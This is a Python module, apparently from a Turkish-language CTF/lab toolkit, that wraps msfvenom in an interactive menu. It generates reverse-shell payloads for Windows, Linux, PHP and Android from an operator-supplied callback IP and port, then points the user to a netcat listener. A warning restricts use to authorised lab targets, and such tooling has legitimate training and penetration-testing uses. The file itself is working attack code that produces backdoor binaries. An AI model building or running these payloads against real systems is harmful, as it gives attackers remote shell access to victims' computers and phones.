"""
MSFVENOM Modülü - CTF/lab ortamları için çeşitli formatlarda payload üretir.
"""

from Tools.common import (
    RED,
    RESET,
    ask_non_empty,
    ask_optional,
    print_module_header,
    run_command,
)

OPTIONS = [
    ("1", "Windows exe : windows/x64/shell_reverse_tcp (-f exe)"),
    ("2", "Linux elf   : linux/x64/shell_reverse_tcp (-f elf)"),
    ("3", "PHP         : php/reverse_php (-f raw)"),
    ("4", "Android apk : android/meterpreter/reverse_tcp (-o .apk)"),
]

PAYLOAD_MAP = {
    "1": ("windows/x64/shell_reverse_tcp", "exe", "shell.exe"),
    "2": ("linux/x64/shell_reverse_tcp", "elf", "shell.elf"),
    "3": ("php/reverse_php", "raw", "shell.php"),
    "4": ("android/meterpreter/reverse_tcp", None, "shell.apk"),
}


def run() -> None:
    """Msfvenom menüsünü çalıştırır."""
    print_module_header(
        category_title="MSFVENOM (Payload Üretici)",
        description="CTF hedefleri için reverse shell payload dosyaları oluşturur.",
        options=OPTIONS,
        warning="Sadece CTF/lab ortamında, izinli hedeflerde kullan",
    )

    while True:
        choice = input("Payload Seçimi (ID): ").strip()
        if choice == "0":
            return

        if choice in PAYLOAD_MAP:
            payload, fmt, default_out = PAYLOAD_MAP[choice]
            lhost = ask_non_empty("LHOST (Sizin VPN/tun0 veya yerel IP adresiniz): ")
            lport = ask_non_empty("LPORT (Dinlenecek port, örn: 4444): ")
            out_file = ask_optional(f"Çıktı dosya adı (varsayılan: {default_out}): ") or default_out

            cmd = ["msfvenom", "-p", payload, f"LHOST={lhost}", f"LPORT={lport}"]
            if fmt:
                cmd.extend(["-f", fmt])
            cmd.extend(["-o", out_file])

            notes = (
                f"-p {payload}: Seçilen payload | LHOST={lhost}: Bağlanılacak IP | "
                f"LPORT={lport}: Bağlanılacak port | -o {out_file}: Çıktı dosyası."
            )
            run_command(
                cmd,
                param_notes=notes,
                post_note="Şimdi NETCAT kategorisinden Dinleyici seç ve aynı portta dinle.",
            )
            return

        print(f"{RED}[!] Geçersiz ID{RESET}")
